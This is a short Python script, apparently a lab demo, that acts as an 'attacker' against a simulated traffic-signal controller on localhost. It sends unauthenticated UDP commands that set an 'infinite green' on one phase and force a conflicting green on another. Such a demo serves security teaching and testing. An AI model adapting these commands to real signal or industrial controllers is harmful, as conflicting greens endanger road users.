import socket
import json
import time

CTRL_HOST = "127.0.0.1"
CTRL_PORT = 5000


def send(msg):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.sendto(json.dumps(msg).encode(), (CTRL_HOST, CTRL_PORT))


def demo_infinite_green():
    print("[Attacker] Sending malicious SET to create 'infinite green' on phase 1...")
    # set phase 1 green absurdly high
    msg = {"cmd": "SET_GREEN", "phase": 1, "green": 999}
    send(msg)


def demo_conflicting_green():
    print("[Attacker] Forcing conflicting green on phase 2...")
    msg = {"cmd": "FORCE_STATE", "phase": 2, "state": "GREEN"}
    send(msg)


if __name__ == "__main__":
    print("[Attacker] Waiting 5 seconds before launching attacks (let system stabilize)...")
    time.sleep(5)
    demo_infinite_green()
    time.sleep(5)
    demo_conflicting_green()
    print("[Attacker] Done. You can re-run or send other payloads by editing this script.")
